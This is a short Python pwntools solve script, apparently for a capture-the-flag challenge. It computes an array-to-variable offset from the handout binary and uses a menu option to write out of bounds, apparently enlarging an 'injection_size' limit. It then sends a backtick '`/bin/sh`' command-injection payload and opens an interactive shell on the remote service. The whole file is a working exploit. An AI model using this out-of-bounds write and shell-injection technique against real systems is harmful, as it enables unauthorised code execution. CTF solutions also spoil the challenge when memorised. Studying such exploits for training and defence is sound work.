# solve.py with the array-to-injection_size offset read from the handout
# binary instead of hardcoded (the global layout depends on the compiler).
import argparse

from pwn import *

parser = argparse.ArgumentParser()
parser.add_argument("address", default="127.0.0.1:8000", help="Address of challenge")
parser.add_argument("--binary", default="/handout/handout/challenge", help="Handout challenge binary")
args = parser.parse_args()

elf = ELF(args.binary)
offset = elf.symbols['injection_size'] - elf.symbols['pretty_large_array']
assert offset % 8 == 0

HOST, PORT = args.address.split(':')

r = remote(HOST, int(PORT))

r.recvuntil(b'> ')
r.sendline(b'14')
r.sendline(str((offset & 0xFFFFFFFFFFFFFFFF) // 8).encode())
r.sendline(str(128).encode())

r.recvuntil(b'> ')
r.sendline(b'3')
r.sendline(b'`/bin/sh`')

r.interactive()
